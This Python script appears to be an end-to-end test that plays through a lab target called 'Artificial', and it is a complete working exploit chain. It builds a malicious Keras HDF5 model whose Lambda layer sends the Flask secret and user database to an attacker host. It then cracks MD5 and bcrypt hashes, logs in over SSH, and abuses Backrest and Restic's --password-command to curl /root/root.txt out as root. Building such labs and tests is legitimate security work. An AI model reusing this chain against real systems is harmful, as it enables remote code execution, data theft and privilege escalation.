#!/usr/bin/env python3
"""Independent network-only player for the Artificial single-target E2E."""
from __future__ import annotations

import base64
import bcrypt
import hashlib
import http.cookiejar
import io
import json
import os
import re
import socket
import subprocess
import tarfile
import tempfile
import threading
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from urllib.error import HTTPError, URLError
from urllib.parse import urlencode, urljoin
from urllib.request import HTTPCookieProcessor, Request, build_opener, urlopen

import tensorflow as tf


TARGET = os.environ.get("TARGET", "artificial.trytopwn.test")
STAGE = os.environ.get("ARTIFICIAL_STAGE", "full").lower()
if STAGE not in {"web", "full"}:
    raise SystemExit("ARTIFICIAL_STAGE must be web or full")
EXPECTED = {
    "web": os.environ["EXPECTED_WEB_FLAG"],
    "database": os.environ["EXPECTED_DATABASE_FLAG"],
    "user": os.environ["EXPECTED_USER_FLAG"],
    "backrest_jwt": os.environ["EXPECTED_BACKREST_JWT_FLAG"],
    "backrest_snapshot": os.environ["EXPECTED_BACKREST_SNAPSHOT_FLAG"],
    "root": os.environ["EXPECTED_ROOT_FLAG"],
    "flask_secret_key": os.environ["EXPECTED_FLASK_SECRET_KEY"],
    "backrest_jwt_secret": os.environ["EXPECTED_BACKREST_JWT_SECRET"],
}
BASE_URL = "http://" + TARGET
CALLBACK_URL = "http://artificial-attacker:8000"
CAPTURE = {"loot": None, "root": None, "root_uid": None}
EVENTS = {"loot": threading.Event(), "root": threading.Event()}
LOCK = threading.Lock()


class CaptureHandler(BaseHTTPRequestHandler):
    def do_POST(self):
        length = int(self.headers.get("Content-Length", "0"))
        body = self.rfile.read(length)
        response = b"ok"
        with LOCK:
            if self.path == "/loot":
                CAPTURE["loot"] = json.loads(body.decode("utf-8"))
                EVENTS["loot"].set()
            elif self.path == "/root":
                CAPTURE["root"] = body.decode("utf-8").strip()
                CAPTURE["root_uid"] = self.headers.get("X-Uid")
                EVENTS["root"].set()
                # Return the actual repository password so Restic can finish check.
                response = b"repo-pass"
        self.send_response(200)
        self.send_header("Content-Length", str(len(response)))
        self.end_headers()
        self.wfile.write(response)

    def log_message(self, fmt, *args):
        return


def start_capture_server():
    server = ThreadingHTTPServer(("0.0.0.0", 8000), CaptureHandler)
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    return server


def http_request(opener, path, data=None, headers=None, timeout=30):
    req = Request(BASE_URL + path, data=data, headers=headers or {})
    with opener.open(req, timeout=timeout) as response:
        return response.read()


def build_malicious_model(destination: Path):
    # This function is serialized into the legacy HDF5 Lambda layer. During
    # payload creation the target-only paths do not exist; on the target the
    # same code reads the real Web Flag and SQLite user table as UID 1001.
    def exploit(x):
        import json
        import os
        import sqlite3
        import urllib.request

        db_path = "/home/app/app/instance/users.db"
        flask_secret = os.environ.get("FLASK_SECRET_KEY", "")
        if flask_secret and os.path.isfile(db_path):
            connection = sqlite3.connect(db_path)
            rows = connection.execute(
                "SELECT username, email, password, id FROM user ORDER BY id"
            ).fetchall()
            models = connection.execute(
                "SELECT filename, path, user_id FROM model ORDER BY id"
            ).fetchall()
            connection.close()
            payload = json.dumps({
                "flask_secret": flask_secret,
                "rows": rows,
                "models": models,
            }).encode("utf-8")
            request = urllib.request.Request(
                "http://artificial-attacker:8000/loot",
                data=payload,
                headers={"Content-Type": "application/json"},
                method="POST",
            )
            urllib.request.urlopen(request, timeout=8).read()
        return x

    model = tf.keras.Sequential([
        tf.keras.layers.Input(shape=(64,)),
        tf.keras.layers.Lambda(exploit),
    ])
    model.compile()
    model.save(str(destination), include_optimizer=False)


def build_benign_model(destination: Path):
    model = tf.keras.Sequential([
        tf.keras.layers.Input(shape=(64,)),
        tf.keras.layers.Dense(1, activation="linear"),
    ])
    model.compile(optimizer="adam", loss="mse")
    model.save(str(destination), include_optimizer=False)


def upload_model(opener, model_path: Path, filename: str):
    boundary = "----ArtificialE2EBoundary7MA4YWxkTrZu0gW"
    model_bytes = model_path.read_bytes()
    body = (
        ("--" + boundary + "\r\n").encode()
        + ('Content-Disposition: form-data; name="model"; filename="' + filename + '"\r\n').encode()
        + b"Content-Type: application/x-hdf5\r\n\r\n"
        + model_bytes
        + ("\r\n--" + boundary + "--\r\n").encode()
    )
    http_request(
        opener,
        "/upload",
        data=body,
        headers={"Content-Type": "multipart/form-data; boundary=" + boundary}
    )


def model_id_from_dashboard(dashboard: str, filename: str) -> str:
    match = re.search(re.escape(filename) + r'.*?href="/predict/(\d+)"', dashboard, re.S)
    if not match:
        raise RuntimeError(filename + " was not listed on the learner dashboard")
    return match.group(1)


def upload_and_trigger(opener, model_path: Path):
    credentials = {
        "username": "e2e_learner",
        "email": "e2e_learner@artificial.trytopwn.test",
        "password": "e2e-temporary-password"
    }
    register_body = urlencode(credentials).encode("utf-8")
    registration = http_request(
        opener,
        "/register",
        data=register_body,
        headers={"Content-Type": "application/x-www-form-urlencoded"}
    ).decode("utf-8", "replace")
    if "Model dashboard" not in registration:
        raise RuntimeError("registration did not create and sign in the learner")

    duplicate = build_opener(HTTPCookieProcessor(http.cookiejar.CookieJar()))
    duplicate_result = http_request(
        duplicate,
        "/register",
        data=register_body,
        headers={"Content-Type": "application/x-www-form-urlencoded"}
    ).decode("utf-8", "replace")
    if "That account already exists." not in duplicate_result:
        raise RuntimeError("duplicate registration was not rejected with a useful message")

    upload_model(opener, model_path, "e2e-model.h5")
    dashboard = http_request(opener, "/dashboard").decode("utf-8", "replace")
    malicious_model_id = model_id_from_dashboard(dashboard, "e2e-model.h5")
    # The real TensorFlow load_model/predict path must invoke the serialized Lambda.
    prediction = http_request(opener, "/predict/" + malicious_model_id, timeout=120).decode("utf-8", "replace")
    if "Prediction result" not in prediction or "e2e-model.h5" not in prediction:
        raise RuntimeError("the uploaded HDF5 model did not produce the normal prediction page")

    benign_model_path = model_path.with_name("normal-model.h5")
    build_benign_model(benign_model_path)
    upload_model(opener, benign_model_path, "normal-model.h5")
    dashboard = http_request(opener, "/dashboard").decode("utf-8", "replace")
    benign_model_id = model_id_from_dashboard(dashboard, "normal-model.h5")
    prediction = http_request(opener, "/predict/" + benign_model_id, timeout=120).decode("utf-8", "replace")
    if "Prediction result" not in prediction or "normal-model.h5" not in prediction:
        raise RuntimeError("a normal uploaded HDF5 model did not produce a prediction result")


def check_auth_lifecycle(opener):
    credentials = {"username": "e2e_learner", "password": "e2e-temporary-password"}
    authenticated_home = http_request(opener, "/").decode("utf-8", "replace")
    if 'href="/logout"' not in authenticated_home or 'href="/login"' in authenticated_home or 'href="/register"' in authenticated_home:
        raise RuntimeError("authenticated navigation does not expose Log out or still advertises Login/Register")
    if "Open dashboard" not in authenticated_home:
        raise RuntimeError("authenticated home page does not link to the model dashboard")

    http_request(opener, "/logout")
    protected_dashboard = http_request(opener, "/dashboard").decode("utf-8", "replace")
    if "Sign in" not in protected_dashboard or "Model dashboard" in protected_dashboard:
        raise RuntimeError("logout did not invalidate the dashboard session")

    invalid = build_opener(HTTPCookieProcessor(http.cookiejar.CookieJar()))
    invalid_result = http_request(
        invalid,
        "/login",
        data=urlencode({"username": credentials["username"], "password": "wrong-password"}).encode("utf-8"),
        headers={"Content-Type": "application/x-www-form-urlencoded"}
    ).decode("utf-8", "replace")
    if "Invalid username or password." not in invalid_result:
        raise RuntimeError("invalid web login was not rejected with a useful message")

    valid_result = http_request(
        opener,
        "/login",
        data=urlencode(credentials).encode("utf-8"),
        headers={"Content-Type": "application/x-www-form-urlencoded"}
    ).decode("utf-8", "replace")
    if "Model dashboard" not in valid_result or "e2e-model.h5" not in valid_result or "normal-model.h5" not in valid_result:
        raise RuntimeError("valid web login did not restore access to the learner's models")

    authenticated_home = http_request(opener, "/").decode("utf-8", "replace")
    if 'href="/logout"' not in authenticated_home or "Open dashboard" not in authenticated_home:
        raise RuntimeError("authenticated navigation was not restored after login")
    http_request(opener, "/logout")
    protected_dashboard = http_request(opener, "/dashboard").decode("utf-8", "replace")
    if "Sign in" not in protected_dashboard or "Model dashboard" in protected_dashboard:
        raise RuntimeError("second logout did not invalidate the dashboard session")
    print("PASS: duplicate registration, invalid/valid login, logout and authenticated navigation")


def crack_md5(digest: str) -> str:
    candidates = [
        "password", "123456", "letmein", "qwerty", "mattp005numbertwo",
        "admin", "welcome", "iloveyou"
    ]
    for candidate in candidates:
        if hashlib.md5(candidate.encode("utf-8")).hexdigest() == digest.lower():
            return candidate
    raise RuntimeError("the original gael MD5 digest was not recovered by the E2E wordlist")


def ssh_base_options():
    return [
        "-o", "StrictHostKeyChecking=no",
        "-o", "UserKnownHostsFile=/dev/null",
        "-o", "PreferredAuthentications=password",
        "-o", "PubkeyAuthentication=no",
        "-o", "ConnectTimeout=10",
        "-o", "LogLevel=ERROR",
    ]


def run_ssh(password: str, command: list[str], timeout=40):
    result = subprocess.run(
        ["sshpass", "-p", password, "ssh", *ssh_base_options(), "gael@" + TARGET, *command],
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE,
        text=True,
        timeout=timeout,
    )
    if result.returncode != 0:
        raise RuntimeError("SSH command failed: " + result.stderr[-1200:])
    return result.stdout


def copy_backrest_archive(password: str, destination: Path):
    options = ssh_base_options()
    scp_options = []
    for index in range(0, len(options), 2):
        scp_options.extend(["-o", options[index + 1]])
    result = subprocess.run(
        ["sshpass", "-p", password, "scp", *scp_options,
         "gael@" + TARGET + ":/var/backups/backrest_backup.tar.gz", str(destination)],
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE,
        text=True,
        timeout=40,
    )
    if result.returncode != 0:
        raise RuntimeError("could not retrieve the sysadm-readable Backrest archive: " + result.stderr[-1200:])


def recover_backrest_password(archive_path: Path) -> tuple:
    with tarfile.open(archive_path, mode="r:*") as archive:
        members = archive.getnames()
        config_name = "backrest/.config/backrest/config.json"
        jwt_name = "backrest/jwt-secret"
        if config_name not in members or jwt_name not in members:
            raise RuntimeError("Backrest archive is missing its real configuration or JWT signing key")
        jwt_secret = archive.extractfile(jwt_name).read().decode("utf-8").strip()
        if len(jwt_secret.encode("utf-8")) != 64:
            raise RuntimeError("Backrest JWT signing key is not exactly 64 bytes")
        for binary_name in ("backrest/backrest", "backrest/restic"):
            if binary_name not in members:
                raise RuntimeError("Backrest archive is missing its real binary: " + binary_name)
        restic_path = archive_path.parent / "restic-from-backup"
        restic_path.write_bytes(archive.extractfile("backrest/restic").read())
        restic_path.chmod(0o755)
        version = subprocess.run([str(restic_path), "version"], capture_output=True, text=True, timeout=15)
        if version.returncode != 0 or "restic 0.17.3" not in version.stdout:
            raise RuntimeError("the archived Restic binary is not the pinned 0.17.3 release")
        config = json.loads(archive.extractfile(config_name).read().decode("utf-8"))

    users = config.get("auth", {}).get("users", [])
    account = next((user for user in users if user.get("name") == "backrest_root"), None)
    if account is None:
        raise RuntimeError("Backrest backup did not contain the expected account")
    encoded = account.get("passwordBcrypt", "")
    decoded = base64.b64decode(encoded, validate=True)
    for candidate in ["password", "letmein", "!@#$%^", "mattp005numbertwo"]:
        if bcrypt.checkpw(candidate.encode("utf-8"), decoded):
            return candidate, jwt_secret
    raise RuntimeError("the Backrest bcrypt digest was not recovered by the E2E wordlist")


def wait_for_tunnel(process: subprocess.Popen, port: int):
    for _ in range(40):
        if process.poll() is not None:
            raise RuntimeError("SSH tunnel exited before Backrest became reachable")
        try:
            with socket.create_connection(("127.0.0.1", port), timeout=1):
                return
        except OSError:
            time.sleep(0.5)
    raise RuntimeError("Backrest was not reachable through the SSH tunnel")


def connect_post(port: int, path: str, payload: dict, token=None):
    headers = {
        "Content-Type": "application/json",
        "Connect-Protocol-Version": "1",
    }
    if token:
        headers["Authorization"] = "Bearer " + token
    request = Request(
        "http://127.0.0.1:" + str(port) + path,
        data=json.dumps(payload).encode("utf-8"),
        headers=headers,
        method="POST",
    )
    try:
        with urlopen(request, timeout=60) as response:
            raw = response.read()
    except HTTPError as error:
        detail = error.read().decode("utf-8", "replace")
        raise RuntimeError("Backrest API " + path + " failed: " + detail[:1500]) from error
    return json.loads(raw.decode("utf-8")) if raw else {}


def main():
    server = start_capture_server()
    opener = build_opener(HTTPCookieProcessor(http.cookiejar.CookieJar()))
    tunnel = None

    try:
        with tempfile.TemporaryDirectory(prefix="artificial-six-stage-e2e-") as temporary:
            temporary_path = Path(temporary)
            model_path = temporary_path / "e2e-model.h5"
            build_malicious_model(model_path)
            upload_and_trigger(opener, model_path)

            if not EVENTS["loot"].wait(30):
                raise RuntimeError("TensorFlow Lambda did not return the Flask key and SQLite records")
            loot = CAPTURE["loot"] or {}
            flask_secret = loot.get("flask_secret", "")
            if flask_secret != EXPECTED["flask_secret_key"]:
                raise RuntimeError("the exact Flask session-signing key was not recovered")
            if len(flask_secret.encode("utf-8")) != 64 or not flask_secret.startswith(EXPECTED["web"]):
                raise RuntimeError("the Web Flag prefix or 64-byte Flask session key is incorrect")
            print("PASS F1: real HDF5 Lambda deserialization retrieved the actual Flask session key")

            rows = loot.get("rows", [])
            reviewer = next(
                (row for row in rows if EXPECTED["database"] in str(row[0])),
                None,
            )
            if reviewer is None:
                raise RuntimeError("Database Flag was not found in the existing SQLite user table")
            models = loot.get("models", [])
            if not any(model[2] == reviewer[3] and model[0] == "internal-review.h5" for model in models):
                raise RuntimeError("model-review account does not own its valid Model table record")
            print("PASS F2: SQLite model-review account and linked Model record retrieved")

            if STAGE == "web":
                check_auth_lifecycle(opener)
                print("PASS: independent Web Challenge stopped after both Web Flags; no SSH or host-level stage was attempted")
                return

            gael_row = next((row for row in rows if row[0] == "gael"), None)
            if gael_row is None:
                raise RuntimeError("SQLite result did not contain the original gael account")
            gael_password = crack_md5(gael_row[2])
            user_output = run_ssh(gael_password, ["id", "-nG"])
            if "sysadm" not in user_output.split():
                raise RuntimeError("gael did not receive the expected sysadm supplementary group")
            run_ssh(gael_password, ["test", "!", "-r", "/root/root.txt"])
            print("PASS: gael cannot read the root-owned Root Flag file")
            user_flag_output = run_ssh(gael_password, ["cat", "/home/gael/user.txt"])
            if user_flag_output.strip() != EXPECTED["user"]:
                raise RuntimeError("the exact SSH User Flag was not retrieved")
            print("PASS F3: original MD5 credential recovered; real OpenSSH User Flag retrieved")

            archive_path = temporary_path / "backrest_backup.tar.gz"
            copy_backrest_archive(gael_password, archive_path)
            backrest_password, jwt_secret = recover_backrest_password(archive_path)
            if jwt_secret != EXPECTED["backrest_jwt_secret"]:
                raise RuntimeError("the exact Backrest JWT signing key was not recovered")
            if not jwt_secret.startswith(EXPECTED["backrest_jwt"]):
                raise RuntimeError("Backrest JWT Flag prefix does not match the real signing key")
            print("PASS F4: sysadm-readable Backrest archive, actual JWT key and bcrypt credential recovered")

            # Backrest must remain loopback-only; the player reaches it through SSH.
            try:
                with socket.create_connection((TARGET, 9898), timeout=2):
                    raise RuntimeError("Backrest port 9898 was unexpectedly exposed on the target network")
            except OSError:
                pass

            tunnel = subprocess.Popen(
                [
                    "sshpass", "-p", gael_password, "ssh",
                    *ssh_base_options(),
                    "-N", "-L", "127.0.0.1:19898:127.0.0.1:9898",
                    "gael@" + TARGET,
                ],
                stdout=subprocess.DEVNULL,
                stderr=subprocess.DEVNULL,
            )
            wait_for_tunnel(tunnel, 19898)
            time.sleep(1)

            login = connect_post(19898, "/v1.Authentication/Login", {
                "username": "backrest_root",
                "password": backrest_password,
            })
            token = login.get("token")
            if not token:
                raise RuntimeError("real Backrest 1.7.2 authentication did not return a token")

            connect_post(19898, "/v1.Backrest/AddRepo", {
                "id": "artificial-e2e",
                "uri": "/tmp/artificial-e2e-restic",
                "password": "repo-pass",
                "env": [],
                "flags": [],
                "hooks": [],
            }, token)

            # Add a real Backrest plan, run a backup, and retrieve the snapshot
            # through the actual restore operation and signed archive download.
            plan_id = "artificial-e2e-root-scripts"
            config = connect_post(19898, "/v1.Backrest/GetConfig", {}, token)
            plans = [plan for plan in (config.get("plans") or []) if plan.get("id") != plan_id]
            plans.append({
                "id": plan_id,
                "repo": "artificial-e2e",
                "paths": ["/root/scripts"],
            })
            config["plans"] = plans
            connect_post(19898, "/v1.Backrest/SetConfig", config, token)
            connect_post(19898, "/v1.Backrest/Backup", {"value": plan_id}, token)

            snapshot_id = None
            for _ in range(90):
                snapshots = connect_post(19898, "/v1.Backrest/ListSnapshots", {
                    "repoId": "artificial-e2e",
                    "planId": plan_id,
                }, token).get("snapshots", [])
                if snapshots:
                    snapshot_id = snapshots[-1]["id"]
                    break
                time.sleep(1)
            if not snapshot_id:
                raise RuntimeError("Backrest did not create the root-scripts snapshot")

            restore_target = "/tmp/artificial-six-stage-root-scripts-restore"
            connect_post(19898, "/v1.Backrest/Restore", {
                "repoId": "artificial-e2e",
                "planId": plan_id,
                "snapshotId": snapshot_id,
                "path": "/root/scripts",
                "target": restore_target,
            }, token)

            restore_operation = None
            for _ in range(90):
                operations = connect_post(19898, "/v1.Backrest/GetOperations", {
                    "selector": {"planId": plan_id},
                    "lastN": 30,
                }, token).get("operations", [])
                restores = [op for op in operations if op.get("operationRestore") is not None]
                if restores:
                    candidate = restores[-1]
                    if candidate.get("status") in ("STATUS_SUCCESS", 3, "3"):
                        restore_operation = candidate
                        break
                    if candidate.get("status") in ("STATUS_ERROR", 4, "4"):
                        raise RuntimeError("Backrest snapshot restore failed: " + str(candidate))
                time.sleep(1)
            if restore_operation is None:
                raise RuntimeError("Backrest snapshot restore did not complete successfully")

            download = connect_post(19898, "/v1.Backrest/GetDownloadURL", {
                "value": restore_operation["id"],
            }, token)
            download_url = urljoin("http://127.0.0.1:19898/", download.get("value", ""))
            with urlopen(download_url, timeout=60) as response:
                archive_bytes = response.read()
            with tarfile.open(fileobj=io.BytesIO(archive_bytes), mode="r:gz") as archive:
                names = archive.getnames()
                member = next((name for name in names if name.endswith("config.json")), None)
                if member is None or not any(name.endswith("cleanup.sh") for name in names):
                    raise RuntimeError("Backrest snapshot did not contain the real root scripts config and cleanup script")
                snapshot_config = json.loads(archive.extractfile(member).read().decode("utf-8"))
            if snapshot_config.get("audit_reference") != EXPECTED["backrest_snapshot"]:
                raise RuntimeError("Snapshot Flag was not retrieved through Backrest's real restore/download workflow")
            print("PASS F5: real Backrest Plan/Backup/Snapshot/Restore/signed-download retrieved config Flag")

            # Restic tokenizes --password-command and execs it directly;
            # invoke sh explicitly so command substitution runs in the real
            # root-owned Restic password-command process.
            command = (
                "check --password-command 'sh -c \"curl -fsS -X POST "
                "-H X-Uid:$(id -u) "
                "--data-binary @/root/root.txt "
                "http://artificial-attacker:8000/root\"'"
            )
            connect_post(19898, "/v1.Backrest/RunCommand", {
                "repoId": "artificial-e2e",
                "command": command,
            }, token)

            if not EVENTS["root"].wait(90):
                raise RuntimeError("Backrest Restic Run Command did not return the Root Flag")
            if CAPTURE["root"] != EXPECTED["root"]:
                raise RuntimeError("the exact Root Flag was not retrieved through Restic password-command")
            if CAPTURE["root_uid"] != "0":
                raise RuntimeError("the final command did not prove execution in the root process context; callback UID header was " + repr(CAPTURE["root_uid"]))
            print("PASS F6: real Backrest Run Command and Restic password-command executed as UID 0")
            print("PASS: all six Artificial Flags match the committed release Manifest")
            check_auth_lifecycle(opener)

    finally:
        if tunnel is not None:
            tunnel.terminate()
            try:
                tunnel.wait(timeout=5)
            except subprocess.TimeoutExpired:
                tunnel.kill()
        server.shutdown()
        server.server_close()


if __name__ == "__main__":
    main()
